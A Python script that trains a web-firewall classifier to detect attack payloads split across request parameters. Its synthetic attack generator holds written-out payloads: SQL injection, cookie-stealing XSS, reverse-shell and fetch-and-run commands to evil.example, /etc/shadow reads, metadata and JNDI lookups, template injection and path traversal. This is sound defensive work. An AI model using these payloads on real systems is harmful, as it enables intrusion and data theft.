"""Train RequestGraphNetV1 (request_graph_v1.onnx) — Cross-Parameter Split-Payload Verifier.

Shared multi-leaf byte-framing format (must match Python & Rust payload_ml 1:1):
  Carrier tag bytes:
    b'Q' (81): ARGS_GET:*
    b'F' (70): ARGS_POST:*
    b'A' (65): BODY_JSON:* containing '[' (JSON array element)
    b'J' (74): BODY_JSON:* (JSON object value)
    b'K' (75): JSON_KEY:*
    b'H' (72): REQUEST_HEADERS:*
    b'U' (85): REQUEST_URI / other
  Up to 8 operator-bearing leaves: [0x1E, carrier_byte, 0x1F] + leaf_utf8[:60], capped at 384 bytes.
  Byte mapping: pad=0, byte b -> b + 1 (vocab=257).
"""

from __future__ import annotations

import argparse
import hashlib
import json
import random
import time
from pathlib import Path

import numpy as np

MAX_GRAPH_BYTES = 384
MAX_GRAPH_LEAVES = 8
MAX_LEAF_BYTES = 60


def carrier_byte_for_zone(zone: str) -> int:
    if zone.startswith("ARGS_GET:"):
        return ord("Q")
    if zone.startswith("ARGS_POST:"):
        return ord("F")
    if zone.startswith("BODY_JSON:"):
        return ord("A") if "[" in zone else ord("J")
    if zone.startswith("JSON_KEY:"):
        return ord("K")
    if zone.startswith("REQUEST_HEADERS:"):
        return ord("H")
    return ord("U")


def frame_multi_leaves(leaves: list[tuple[str, str]], max_bytes: int = MAX_GRAPH_BYTES) -> bytes:
    buf = bytearray()
    for zone, val in leaves[:MAX_GRAPH_LEAVES]:
        vb = val.encode("utf-8", errors="ignore")[:MAX_LEAF_BYTES]
        if len(buf) + 3 + len(vb) > max_bytes:
            rem = max_bytes - len(buf) - 3
            if rem <= 0:
                break
            vb = vb[:rem]
        buf.append(0x1E)
        buf.append(carrier_byte_for_zone(zone))
        buf.append(0x1F)
        buf.extend(vb)
    return bytes(buf)


def encode_framed_batch(samples: list[bytes], max_bytes: int = MAX_GRAPH_BYTES) -> np.ndarray:
    arr = np.zeros((len(samples), max_bytes), dtype=np.int64)
    for i, b in enumerate(samples):
        n = min(len(b), max_bytes)
        if n > 0:
            arr[i, :n] = np.frombuffer(b[:n], dtype=np.uint8).astype(np.int64) + 1
    return arr


def _sha256(p: Path) -> str:
    return hashlib.sha256(p.read_bytes()).hexdigest()


_BENIGN_DECOYS = [
    ("ARGS_GET:lang", "en-US"),
    ("ARGS_GET:page", "2"),
    ("ARGS_GET:sort", "updated_at--desc"),
    ("ARGS_GET:q", "C++ & Rust"),
    ("ARGS_GET:filter", "price>=10"),
    ("ARGS_GET:ratio", "3/4"),
    ("ARGS_GET:tag", "select_all"),
    ("BODY_JSON:name", "Dr. O'Connor"),
    ("BODY_JSON:note", "See docs/v2; updated >= 2026-01"),
    ("BODY_JSON:expr", "a * (b + c)"),
    ("BODY_JSON:tz", "Europe/Zurich"),
    ("BODY_JSON:ref", "INV-2026-0042"),
    ("ARGS_POST:javax.faces.ViewState", "-4829104712094712094:7192847192847192847"),
    ("BODY_JSON:categories[0]", "necessary"),
    ("BODY_JSON:categories[1]", "analytics"),
    ("BODY_JSON:markdown", "Use `git status` and **bold** text"),
    ("BODY_JSON:html", "<p>Hello <b>world</b></p>"),
    ("BODY_JSON:url", "https://docs.example.org/guide?a=1&b=2"),
    ("BODY_JSON:regex", r"^[a-z0-9_-]{3,24}$"),
    ("BODY_JSON:date", "2026-10-21T08:44:57.282Z"),
]


def _gen_split_attack(rng: random.Random) -> bytes:
    kind = rng.choice(["sqli_comment", "sqli_clause", "xss_split", "cmdi_argv", "ssti_split", "proto_nosql", "lfi_split"])
    z_q = ["ARGS_GET:a", "ARGS_GET:b", "ARGS_GET:c", "ARGS_GET:d", "ARGS_GET:e"]
    z_f = ["ARGS_POST:p1", "ARGS_POST:p2", "ARGS_POST:p3", "ARGS_POST:p4"]
    z_a = [f"BODY_JSON:items[{i}]" for i in range(6)]
    z_c = [f"BODY_JSON:cmd[{i}]" for i in range(5)]
    leaves: list[tuple[str, str]] = []

    if kind == "sqli_comment":
        zones = rng.choice([z_q, z_f, z_a])
        op = rng.choice(["UNION", "SELECT", "OR", "AND"])
        kw2 = rng.choice(["SELECT", "FROM", "WHERE", "HAVING"])
        tail = rng.choice(["1,2,3--", "password/**/FROM/**/users--", "pg_sleep(5)--", "NULL,version()--", "1=1#"])
        parts = rng.choice([
            [f"1'/*", f"*/{op}/*", f"*/{kw2}/*", f"*/{tail}"],
            [f"0'/*!50000{op}*/", f"/*!50000{kw2}*/", f"{tail}"],
            ["-1'/*", "*/UNION/*", "*/ALL/*", "*/SELECT/*", f"*/{tail}"],
            ["1)/*", f"*/{op}/*", f"*/{tail}"],
            ["x'/*", "*/AND/*", "*/sleep(5)/*", "*/-- -"],
        ])
        for i, pt in enumerate(parts):
            leaves.append((zones[i % len(zones)], pt))
            if rng.random() < 0.35 and len(leaves) < 7:
                leaves.append(rng.choice(_BENIGN_DECOYS))
    elif kind == "sqli_clause":
        zones = rng.choice([z_q, z_f, z_a])
        parts = rng.choice([
            ["1' OR ", "'a'=", "'a'--"],
            ["admin'-- ", "UNION ", "SELECT 1,2"],
            ["1; ", "SELECT ", "pg_sleep(", "5)"],
            ["' OR 1=1", " UNION ALL ", "SELECT null,null--"],
            ["1 AND ", "WAITFOR ", "DELAY '0:0:5'"],
            ["' UNION ", "SELECT @@version", " FROM dual--"],
        ])
        for i, pt in enumerate(parts):
            leaves.append((zones[i % len(zones)], pt))
    elif kind == "xss_split":
        zones = rng.choice([z_q, z_f, z_a])
        ev = rng.choice(["onload", "onerror", "onfocus", "onmouseover", "ontoggle"])
        fn = rng.choice(["alert(1)", "alert(document.domain)", "fetch('//evil.example/'+document.cookie)", "confirm(1)"])
        parts = rng.choice([
            ["<svg/", f"{ev}=", f"{fn}>"],
            ["<img src=x ", f"{ev}=", f"{fn}>"],
            ["javascript:", f"{fn}"],
            ["\"><script>", f"{fn}", "</script>"],
            ["<details open ", f"{ev}=", f"eval(atob('YWxlcnQoMSk='))>"],
        ])
        for i, pt in enumerate(parts):
            leaves.append((zones[i % len(zones)], pt))
    elif kind == "cmdi_argv":
        zones = rng.choice([z_c, z_a, z_q, z_f])
        shell = rng.choice(["/bin/sh", "sh", "/bin/bash", "bash", "cmd.exe", "powershell"])
        flag = "/c" if "cmd" in shell else ("-Command" if "powershell" in shell else "-c")
        cmd = rng.choice([
            "id; cat /etc/passwd",
            "whoami && uname -a",
            "curl http://169.254.169.254/latest/meta-data/",
            "nc -e /bin/sh evil.example 4444",
            "wget http://evil.example/s.sh | sh",
            "cat /etc/shadow",
            "import os;os.system('id')",
        ])
        if rng.random() < 0.35:
            parts = ["python3", "-c", f"import os;os.system('{rng.choice(['id','whoami','uname -a'])}')"]
        elif rng.random() < 0.5:
            parts = [shell, flag, cmd]
        else:
            parts = ["curl", "-s", rng.choice(["http://169.254.169.254/latest/meta-data/", "http://evil.example/rce.sh"])]
            if rng.random() < 0.5:
                parts.append("| sh")
        for i, pt in enumerate(parts):
            leaves.append((zones[i % len(zones)], pt))
    elif kind == "ssti_split":
        zones = rng.choice([z_q, z_f, z_a])
        parts = rng.choice([
            ["${jndi:", "ldap://", "evil.oast.me/a}"],
            ["${jndi:", "rmi://", "10.0.0.1:1099/exp}"],
            ["{{request.", "application.", "__globals__}}"],
            ["{{''.__class__.", "__mro__[1].", "__subclasses__()}}"],
            ["#{T(java.lang.", "Runtime).getRuntime()", ".exec('id')}"],
        ])
        for i, pt in enumerate(parts):
            leaves.append((zones[i % len(zones)], pt))
    elif kind == "proto_nosql":
        k_choice = rng.choice(["__proto__", "constructor.prototype", "$where", "$ne", "$function"])
        if k_choice in ("__proto__", "constructor.prototype"):
            leaves = [
                (f"JSON_KEY:{k_choice}", k_choice),
                ("BODY_JSON:then", "$1:__proto__:then"),
                ("BODY_JSON:status", "resolved_model"),
            ]
            if rng.random() < 0.5:
                leaves.append(("BODY_JSON:polluted", "true"))
        else:
            leaves = [
                (f"JSON_KEY:{k_choice}", k_choice),
                (f"BODY_JSON:filter.{k_choice}", rng.choice(["this.password.match(/.*/)", "function(){return true;}", "1'=='1"])),
                ("ARGS_GET:user", "admin"),
            ]
    else:  # lfi_split
        zones = rng.choice([z_q, z_f, z_a])
        parts = rng.choice([
            ["../..", "/../..", "/etc/passwd"],
            ["php://", "filter/convert.base64-encode/", "resource=config.php"],
            ["..\\", "..\\", "windows\\win.ini"],
            ["/WEB-INF/", "classes/", "application.properties"],
        ])
        for i, pt in enumerate(parts):
            leaves.append((zones[i % len(zones)], pt))

    return frame_multi_leaves(leaves)


def _gen_benign_multileaf(rng: random.Random) -> bytes:
    kind = rng.choice([
        "search_filters",
        "clinical_jsf",
        "json_obj_punct",
        "json_array_benign",
        "graphql",
        "code_docs_multi",
        "analytics_ad_pixel_get",
        "json_event_batch_monorail",
        "csp_violation_report_json",
        "media_streaming_playback_get",
        "protobuf_jspb_nested_arrays",
    ])
    leaves: list[tuple[str, str]] = []
    if kind == "analytics_ad_pixel_get":
        pool = [
            ("ARGS_GET:dl", f"https://rr{rng.randint(1,9)}---sn-abc{rng.randint(10,99)}.example.org/p?utm_campaign=fall--sale&id={rng.randint(10,999)}"),
            ("ARGS_GET:dr", f"https://shop.example.org/category/women-s--coats?sort=price--asc"),
            ("ARGS_GET:dt", rng.choice(["Men's | Outerwear -- 30% Off", "Women's Shoes & Bags | Sale", "Tech Docs -- Getting Started"])),
            ("ARGS_GET:ev", rng.choice(["select_promotion", "select_item", "script_loaded", "page_onload", "view_item_list"])),
            ("ARGS_GET:data", f"ev=select_item;currency={rng.choice(['USD','EUR'])};val=${rng.randint(10,299)}.{rng.randint(0,99):02d}"),
            ("ARGS_GET:gclid", f"EAIaIQobChMI--{rng.randint(100000,999999)}--test_{rng.randint(10,99)}"),
            ("ARGS_GET:u_w", f"{rng.choice([1280,1440,1920])}x{rng.choice([720,900,1080])}"),
            ("ARGS_GET:cs", rng.choice(["1", "consent=necessary;analytics=1", "en-US|USD"])),
            ("ARGS_GET:t", rng.choice(["onload_done", "script_timing", "dom_ready=412ms"])),
        ]
        rng.shuffle(pool)
        leaves = pool[: rng.randint(5, 8)]
    elif kind == "json_event_batch_monorail":
        ev_pool = [
            f"https://shop.example.org/products/jacket--{rng.randint(10,99)}?ref=home",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0",
            "https://portal.example.org/search?q=winter+coat",
            rng.choice(["select_item", "view_cart", "add_to_cart", "script_loaded"]),
            '"initiatorType":"script","transferSize":4821',
            "div.product-grid > a.btn-primary",
            f"${rng.randint(29, 399)}.00",
            '{"sku":"JKT-9","label":"Women\'s Coat"}',
            f"slug=autumn--collection--{rng.randint(2024,2026)}",
            f"ts={rng.randint(1700000000,1799999999)};tz=UTC",
            rng.choice(["checkout_onload", "payment_script_ready", "order_select_store", "analytics_exec_time"]),
            f"https://app.example.org/checkout?step=select&ref=banner--{rng.randint(1,99)}",
        ]
        k = rng.randint(2, 8)
        rng.shuffle(ev_pool)
        sub_keys = ("", ".meta.url", ".data.name", ".payload.label", ".context.ua", ".attrs.selector")
        arr_name = rng.choice(["events", "records", "batch", "items"])
        leaves = [(f"BODY_JSON:{arr_name}[{i}]{rng.choice(sub_keys)}", v) for i, v in enumerate(ev_pool[:k])]
    elif kind == "csp_violation_report_json":
        leaves = [
            ("BODY_JSON:csp-report.document-uri", f"https://shop.example.org/{rng.choice(['checkout','account','cart'])}"),
            ("BODY_JSON:csp-report.referrer", "https://portal.example.org/"),
            ("BODY_JSON:csp-report.violated-directive", rng.choice(["script-src-elem", "script-src", "img-src", "connect-src"])),
            ("BODY_JSON:csp-report.effective-directive", rng.choice(["script-src", "style-src", "connect-src"])),
            ("BODY_JSON:csp-report.original-policy", "default-src 'self'; script-src 'self' 'unsafe-inline' 'unsafe-eval'; img-src * data:"),
            ("BODY_JSON:csp-report.blocked-uri", rng.choice(["inline", "eval", "https://metrics.example.net/beacon.js"])),
            ("BODY_JSON:csp-report.disposition", rng.choice(["enforce", "report"])),
        ]
        rng.shuffle(leaves)
        leaves = leaves[: rng.randint(5, 7)]
    elif kind == "media_streaming_playback_get":
        pool = [
            ("ARGS_GET:mime", rng.choice(['video/webm; codecs="vp9, opus"', 'video/mp4; codecs="avc1.640028, mp4a.40.2"'])),
            ("ARGS_GET:sparams", "expire,ei,ip,id,itag,source,mime,ns,gir,clen,dur,lmt"),
            ("ARGS_GET:host_hint", f"rr{rng.randint(1,9)}---sn-ab02a0n{rng.randint(1,9)}.video.example.org"),
            ("ARGS_GET:range", f"0-{rng.choice([131071, 262143, 524287])}"),
            ("ARGS_GET:sig", f"AOq0QJ8wRQIg--ab{rng.randint(10000,99999)}cd_ef"),
            ("ARGS_GET:cpn", f"x9K{rng.randint(1000,9999)}mP--2Q"),
            ("ARGS_GET:itag", str(rng.choice([18, 22, 137, 248, 251]))),
            ("ARGS_GET:clen", str(rng.randint(100000, 9999999))),
        ]
        rng.shuffle(pool)
        leaves = pool[: rng.randint(5, 8)]
    elif kind == "protobuf_jspb_nested_arrays":
        pool = [
            '"Chromium";v="131", "Not?A_Brand";v="99"',
            "eyJhbGciOiJIUzI1NiJ9--abc_123",
            "flags=h2;quic=1;prefetch=0;locale=en-US",
            f"https://app.example.org/view?step={rng.randint(1,5)}&ok=1",
            f"173{rng.randint(1000000,9999999)}",
            "1920x1080|24|en-US|UTC+0",
            "select=0;mode=auto;ver=2.4",
            f"chk={rng.randint(10000,99999)};tag=a--b",
        ]
        rng.shuffle(pool)
        leaves = [(f"BODY_JSON:p[{i}]", v) for i, v in enumerate(pool[: rng.randint(4, 8)])]
    elif kind == "search_filters":
        k = rng.randint(2, 6)
        pool = [
            ("ARGS_GET:q", rng.choice(["O'Brien's clinic", "C++ & Rust", "select/option guide", "union station bern", "where to eat"])),
            ("ARGS_GET:sort", rng.choice(["created_at--desc", "updated--asc", "name:asc", "score:desc"])),
            ("ARGS_GET:filter", rng.choice(["status=active", "age>=18", "score>0.5", "cat/sub=med", "role=read|write"])),
            ("ARGS_GET:range", rng.choice(["[2025-01,2026-12]", "(10..50)", "1/2", "100-200"])),
            ("ARGS_GET:comment", rng.choice(["see section 3; updated", "note: ok (verified)", "a'b c'd"])),
            ("ARGS_GET:format", rng.choice(["csv", "json", "xml", "pdf"])),
            ("ARGS_GET:expr", rng.choice(["x+y=z", "p<0.05", "n>=100"])),
        ]
        rng.shuffle(pool)
        leaves = pool[:k]
    elif kind == "clinical_jsf":
        leaves = [
            ("ARGS_POST:javax.faces.ViewState", f"-{rng.randint(10**12, 10**15)}:{rng.randint(10**12, 10**15)}"),
            ("ARGS_POST:innerApplication:patientSearch", '{"file":"","parameters":[],"storageaddlang":false,"usewaitingimage":true}'),
            ("ARGS_POST:innerApplication:filter", rng.choice(["name='Mueller'", "dob>=1960-01-01", "dept/unit=cardio", "icd=I25.1;E11.9"])),
            ("ARGS_POST:innerApplication:submit", "search"),
        ]
        if rng.random() < 0.5:
            leaves.append(("BODY_JSON:categories[0]", "necessary"))
            leaves.append(("BODY_JSON:consent_date", "2026-10-21T08:44:57.282Z"))
    elif kind == "json_obj_punct":
        k = rng.randint(2, 6)
        pool = [
            ("BODY_JSON:title", rng.choice(["How to use SELECT in SQL", "Understanding /* comments */ in C", "React hooks -- overview", "O'Reilly Book"])),
            ("BODY_JSON:body", rng.choice(["<p>Paragraph with <b>bold</b> text.</p>", "Use $HOME/bin or ${PATH} in bash", "Value is a >= b && c < d", "See [link](https://example.org/a/b)"])),
            ("BODY_JSON:command_doc", rng.choice(["Run ls -la; check output", "sh build.sh --release", "git diff main..dev"])),
            ("BODY_JSON:regex", rng.choice([r"^[A-Za-z0-9_.-]+$", r"\d{4}-\d{2}-\d{2}", r"(foo|bar)+"])),
            ("BODY_JSON:author", rng.choice(["Jean-Luc D'Arcy", "M. Keller (CH)", "user@example.org"])),
            ("BODY_JSON:meta", rng.choice(['{"a":1,"b":2}', "k1=v1;k2=v2", "path/to/file.txt"])),
            ("BODY_JSON:template", rng.choice(["Hello {{name}}!", "Price: ${amount}", "Dear {user}, welcome"])),
        ]
        rng.shuffle(pool)
        leaves = pool[:k]
    elif kind == "json_array_benign":
        arr_pool = [
            "necessary", "analytics", "C++", "C#", "R/Python", "a>=b", "x<y", "O'Connor",
            "2026-01-01", "v1.2.3", "item-1", "read|write", "notes;misc", "/* header */",
            "<b>ok</b>", "dept/cardio", "flag--verbose", "bin/app", "docs/readme.md",
            "foo(bar)", "a+b=c", "100% done", "email@example.org", "path/sub",
        ]
        k = rng.randint(2, 6)
        vals = rng.sample(arr_pool, k)
        leaves = [(f"BODY_JSON:tags[{i}]", v) for i, v in enumerate(vals)]
    elif kind == "graphql":
        leaves = [
            ("BODY_JSON:operationName", rng.choice(["GetPatients", "ListOrders", "SearchDocs"])),
            ("BODY_JSON:query", "query GetItems($id: ID!, $limit: Int) { items(id: $id, limit: $limit) { id title status } }"),
            ("BODY_JSON:variables.id", f"ord-{rng.randint(1000, 9999)}"),
            ("BODY_JSON:variables.filter", rng.choice(["active|pending", "date>=2026-01-01", "name='Smith'"])),
        ]
    else:
        leaves = [
            ("BODY_JSON:snippet", rng.choice(["const a = b ?? c;", "SELECT name FROM docs WHERE id = ?", "if (x < 10 && y > 2) return;", "<div>hello</div>"])),
            ("BODY_JSON:lang", rng.choice(["sql", "javascript", "python", "html", "markdown"])),
            ("BODY_JSON:note", rng.choice(["documentation example", "unit test case", "UI label", "release note"])),
            ("ARGS_GET:rev", f"v{rng.randint(1,9)}.{rng.randint(0,9)}.{rng.randint(0,9)}"),
        ]
    return frame_multi_leaves(leaves)


def train_and_export(out_dir: Path, *, n_total: int = 400_000, epochs: int = 18, batch_size: int = 512, seed: int = 2027) -> dict:
    import onnxruntime as ort
    import torch
    import torch.nn as nn
    from sklearn.metrics import roc_auc_score
    from torch.utils.data import DataLoader, TensorDataset

    torch.manual_seed(seed)
    np.random.seed(seed)
    rng = random.Random(seed)
    device = torch.device("cuda" if torch.cuda.is_available() else "cpu")
    print(f"[request_graph] device={device}, generating {n_total} multi-leaf requests...", flush=True)

    t0 = time.time()
    n_neg = int(n_total * 0.65)
    n_pos = n_total - n_neg
    samples = [_gen_split_attack(rng) for _ in range(n_pos)] + [_gen_benign_multileaf(rng) for _ in range(n_neg)]
    labels = [1.0] * n_pos + [0.0] * n_neg
    idx = list(range(n_total))
    rng.shuffle(idx)
    samples = [samples[i] for i in idx]
    y_all = np.array([labels[i] for i in idx], dtype=np.float32)
    x_all = encode_framed_batch(samples, MAX_GRAPH_BYTES)

    n_tr = int(n_total * 0.80)
    n_va = int(n_total * 0.10)
    x_tr, y_tr = x_all[:n_tr], y_all[:n_tr]
    x_va, y_va = x_all[n_tr : n_tr + n_va], y_all[n_tr : n_tr + n_va]
    x_te, y_te = x_all[n_tr + n_va :], y_all[n_tr + n_va :]
    print(f"[request_graph] data ready in {time.time()-t0:.1f}s (train={len(y_tr)}, val={len(y_va)}, test={len(y_te)})", flush=True)

    class FastSepResBlock(nn.Module):
        def __init__(self, ch: int, dilation: int) -> None:
            super().__init__()
            pad = 2 * dilation
            self.dw = nn.Conv1d(ch, ch, kernel_size=5, padding=pad, dilation=dilation, groups=ch, bias=False)
            self.bn1 = nn.BatchNorm1d(ch)
            self.pw = nn.Conv1d(ch, ch, kernel_size=1, bias=False)
            self.bn2 = nn.BatchNorm1d(ch)

        def forward(self, x: torch.Tensor, mask_c: torch.Tensor) -> torch.Tensor:
            h = torch.relu(self.bn1(self.dw(x)))
            h = self.bn2(self.pw(h))
            return torch.relu(x + h) * mask_c

    class ExplicitMHA(nn.Module):
        """ONNX opset-17 friendly Pre-LN Multi-Head Self-Attention with dynamic batch & seq."""

        def __init__(self, dim: int = 128, n_heads: int = 4, dropout: float = 0.15) -> None:
            super().__init__()
            self.n_heads = n_heads
            self.head_dim = dim // n_heads
            self.scale = self.head_dim ** -0.5
            self.norm = nn.LayerNorm(dim)
            self.qkv = nn.Linear(dim, dim * 3, bias=False)
            self.proj = nn.Linear(dim, dim)
            self.drop = nn.Dropout(dropout)

        def forward(self, x: torch.Tensor, mask_t: torch.Tensor) -> torch.Tensor:
            b, t, d = x.shape
            h = self.norm(x)
            qkv = self.qkv(h).view(b, t, 3, self.n_heads, self.head_dim)
            q = qkv[:, :, 0].permute(0, 2, 1, 3)
            k = qkv[:, :, 1].permute(0, 2, 1, 3)
            v = qkv[:, :, 2].permute(0, 2, 1, 3)
            scores = torch.matmul(q, k.transpose(-2, -1)) * self.scale
            pad_bias = (1.0 - mask_t.view(b, 1, 1, t)) * -1e4
            attn = self.drop(torch.softmax(scores + pad_bias, dim=-1))
            out = torch.matmul(attn, v).permute(0, 2, 1, 3).contiguous().view(b, t, d)
            return x + self.drop(self.proj(out))

    class PreLNTransformerBlock(nn.Module):
        def __init__(self, dim: int = 128, n_heads: int = 4, ff_dim: int = 256, dropout: float = 0.15) -> None:
            super().__init__()
            self.attn = ExplicitMHA(dim=dim, n_heads=n_heads, dropout=dropout)
            self.ff_norm = nn.LayerNorm(dim)
            self.ff1 = nn.Linear(dim, ff_dim)
            self.ff2 = nn.Linear(ff_dim, dim)
            self.drop = nn.Dropout(dropout)

        def forward(self, x: torch.Tensor, mask_t: torch.Tensor) -> torch.Tensor:
            x = self.attn(x, mask_t)
            h = self.ff_norm(x)
            h = self.drop(torch.nn.functional.relu(self.ff1(h)))
            return x + self.drop(self.ff2(h))

    class RequestGraphNetV1(nn.Module):
        def __init__(self, vocab_size: int = 257, emb_dim: int = 64, ch: int = 128, max_pos: int = 256) -> None:
            super().__init__()
            self.emb = nn.Embedding(vocab_size, emb_dim, padding_idx=0)
            self.s3 = nn.Conv1d(emb_dim, 48, kernel_size=3, padding=1, bias=False)
            self.s5 = nn.Conv1d(emb_dim, 48, kernel_size=5, padding=2, bias=False)
            self.s7 = nn.Conv1d(emb_dim, 32, kernel_size=7, padding=3, bias=False)
            self.sbn = nn.BatchNorm1d(ch)
            self.convs = nn.ModuleList([FastSepResBlock(ch, d) for d in (1, 2, 4, 8)])
            self.pos_emb = nn.Parameter(torch.randn(1, max_pos, ch) * 0.02)
            self.tr1 = PreLNTransformerBlock(dim=ch, n_heads=4, ff_dim=256, dropout=0.15)
            self.tr2 = PreLNTransformerBlock(dim=ch, n_heads=4, ff_dim=256, dropout=0.15)
            self.tr_norm = nn.LayerNorm(ch)
            self.head = nn.Sequential(
                nn.Linear(ch * 2, 96),
                nn.ReLU(),
                nn.Dropout(0.15),
                nn.Linear(96, 1),
            )
            self.register_buffer("temperature", torch.tensor(1.0, dtype=torch.float32))

        def forward(self, byte_ids: torch.Tensor) -> torch.Tensor:
            m1 = (byte_ids != 0).float().unsqueeze(1)
            e = self.emb(byte_ids).transpose(1, 2)
            h = torch.relu(self.sbn(torch.cat([self.s3(e), self.s5(e), self.s7(e)], dim=1))) * m1
            for blk in self.convs:
                h = blk(h, m1)
            h = torch.nn.functional.max_pool1d(h, kernel_size=2, stride=2)
            m2 = torch.nn.functional.max_pool1d(m1, kernel_size=2, stride=2)  # [B, 1, L/2]
            ht = h.transpose(1, 2)
            tlen = ht.size(1)
            ht = ht + self.pos_emb[:, :tlen, :]
            mt = m2.squeeze(1)
            ht = self.tr2(self.tr1(ht, mt), mt)
            ht = self.tr_norm(ht)
            mf = m2.transpose(1, 2)
            max_h = ht.masked_fill(mf <= 0.0, -1e4).amax(dim=1)
            mean_h = (ht * mf).sum(dim=1) / mf.sum(dim=1).clamp(min=1.0)
            logit = self.head(torch.cat([max_h, mean_h], dim=-1)).squeeze(-1)
            return logit / self.temperature

    model = RequestGraphNetV1().to(device)
    n_params = sum(p.numel() for p in model.parameters())
    print(f"[request_graph] RequestGraphNetV1 params={n_params}", flush=True)

    tr_loader = DataLoader(
        TensorDataset(torch.from_numpy(x_tr), torch.from_numpy(y_tr)),
        batch_size=batch_size,
        shuffle=True,
    )
    opt = torch.optim.AdamW(model.parameters(), lr=2e-3, weight_decay=2e-4)
    sched = torch.optim.lr_scheduler.CosineAnnealingLR(opt, T_max=epochs)
    loss_fn = nn.BCEWithLogitsLoss()

    def _predict_logits(arr: np.ndarray) -> np.ndarray:
        model.eval()
        outs = []
        with torch.no_grad():
            for s in range(0, len(arr), 1024):
                bx = torch.from_numpy(arr[s : s + 1024]).to(device)
                outs.append(model(bx).cpu().numpy())
        return np.concatenate(outs).astype(np.float64)

    best_auc = -1.0
    best_state = None
    for ep in range(1, epochs + 1):
        model.train()
        tot_loss, n_steps = 0.0, 0
        for bx, by in tr_loader:
            bx, by = bx.to(device), by.to(device)
            opt.zero_grad(set_to_none=True)
            with torch.amp.autocast("cuda", dtype=torch.bfloat16, enabled=(device.type == "cuda")):
                logits = model(bx)
                loss = loss_fn(logits, by * 0.99 + 0.005)
            loss.backward()
            torch.nn.utils.clip_grad_norm_(model.parameters(), 2.0)
            opt.step()
            tot_loss += float(loss.item())
            n_steps += 1
        sched.step()
        va_l = _predict_logits(x_va)
        va_p = 1.0 / (1.0 + np.exp(-np.clip(va_l, -25.0, 25.0)))
        va_auc = float(roc_auc_score(y_va, va_p))
        if va_auc > best_auc:
            best_auc = va_auc
            best_state = {k: v.detach().cpu().clone() for k, v in model.state_dict().items()}
        if ep == 1 or ep % 3 == 0 or ep == epochs:
            print(f"  ep {ep:02d}/{epochs} loss={tot_loss/max(1,n_steps):.5f} val_auc={va_auc:.6f}", flush=True)

    assert best_state is not None
    model.load_state_dict(best_state)
    va_raw_l = _predict_logits(x_va)
    best_t, best_nll = 1.0, 1e9
    for cand_t in np.linspace(0.80, 2.5, 35):
        p = 1.0 / (1.0 + np.exp(-np.clip(va_raw_l / cand_t, -25.0, 25.0)))
        p = np.clip(p, 1e-7, 1.0 - 1e-7)
        nll = float(-(y_va * np.log(p) + (1.0 - y_va) * np.log(1.0 - p)).mean())
        if nll < best_nll:
            best_nll, best_t = nll, float(cand_t)
    model.temperature.fill_(best_t)

    va_l = _predict_logits(x_va)
    va_p = 1.0 / (1.0 + np.exp(-np.clip(va_l, -25.0, 25.0)))
    ben_va = np.sort(va_p[y_va < 0.5])
    alert_thr = max(0.75, min(0.999, float(np.quantile(ben_va, 1.0 - 0.0002))))
    block_thr = min(0.9995, max(0.94, alert_thr + 0.10, float(np.quantile(ben_va, 1.0 - 0.00005))))

    te_l = _predict_logits(x_te)
    te_p = 1.0 / (1.0 + np.exp(-np.clip(te_l, -25.0, 25.0)))
    te_auc = float(roc_auc_score(y_te, te_p))
    metrics = {
        "val_auc": round(best_auc, 6),
        "test_auc": round(te_auc, 6),
        "test_tpr_at_alert": round(float((te_p[y_te >= 0.5] >= alert_thr).mean()), 5),
        "test_fpr_at_alert": round(float((te_p[y_te < 0.5] >= alert_thr).mean()), 6),
        "test_tpr_at_block": round(float((te_p[y_te >= 0.5] >= block_thr).mean()), 5),
        "test_fpr_at_block": round(float((te_p[y_te < 0.5] >= block_thr).mean()), 6),
    }

    out_dir.mkdir(parents=True, exist_ok=True)
    onnx_path = out_dir / "request_graph.onnx"
    model_cpu = model.cpu().eval()
    dummy = torch.ones((1, 128), dtype=torch.long)
    try:
        torch.onnx.export(
            model_cpu,
            dummy,
            str(onnx_path),
            input_names=["byte_ids"],
            output_names=["logit"],
            dynamic_axes={"byte_ids": {0: "batch", 1: "seq"}, "logit": {0: "batch"}},
            opset_version=17,
            dynamo=False,
        )
    except TypeError:
        torch.onnx.export(
            model_cpu,
            dummy,
            str(onnx_path),
            input_names=["byte_ids"],
            output_names=["logit"],
            dynamic_axes={"byte_ids": {0: "batch", 1: "seq"}, "logit": {0: "batch"}},
            opset_version=17,
        )

    so = ort.SessionOptions()
    so.graph_optimization_level = ort.GraphOptimizationLevel.ORT_ENABLE_ALL
    so.intra_op_num_threads = 2
    sess = ort.InferenceSession(str(onnx_path), sess_options=so, providers=["CPUExecutionProvider"])
    with torch.no_grad():
        pt_out = model_cpu(torch.from_numpy(x_te[:16])).numpy()
        pt_l64 = model_cpu(torch.from_numpy(x_te[:4, :64])).numpy()
        pt_l128 = model_cpu(torch.from_numpy(x_te[:4, :128])).numpy()
    ort_out = sess.run(None, {"byte_ids": x_te[:16]})[0].reshape(-1)
    ort_l64 = sess.run(None, {"byte_ids": x_te[:4, :64]})[0].reshape(-1)
    ort_l128 = sess.run(None, {"byte_ids": x_te[:4, :128]})[0].reshape(-1)
    max_diff = float(max(
        np.max(np.abs(pt_out - ort_out)),
        np.max(np.abs(pt_l64 - ort_l64)),
        np.max(np.abs(pt_l128 - ort_l128)),
    ))

    for _ in range(10):
        sess.run(None, {"byte_ids": x_te[:1, :128]})
    lats = []
    for _ in range(100):
        ts0 = time.perf_counter()
        sess.run(None, {"byte_ids": x_te[:1, :128]})
        lats.append((time.perf_counter() - ts0) * 1e6)
    lats.sort()
    metrics["ort_max_abs_diff"] = round(max_diff, 6)
    metrics["cpu_b1_l128_p50_us"] = round(lats[len(lats) // 2], 1)
    metrics["cpu_b1_l128_p99_us"] = round(lats[int(len(lats) * 0.99)], 1)

    manifest = {
        "schema_version": "mtawaf.request_graph.v2",
        "arch": "RequestGraphNetV2",
        "max_bytes": MAX_GRAPH_BYTES,
        "max_leaves": MAX_GRAPH_LEAVES,
        "parameters": n_params,
        "temperature": round(best_t, 5),
        "default_model": "request_graph.onnx",
        "alert_threshold": round(alert_thr, 5),
        "block_threshold": round(block_thr, 5),
        "sha256": {"request_graph.onnx": _sha256(onnx_path)},
        "metrics": metrics,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")
    print(json.dumps(manifest, indent=2), flush=True)
    return manifest


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--out-dir", default="/content/mtawaf_train/request_graph_v2")
    ap.add_argument("--n-total", type=int, default=400_000)
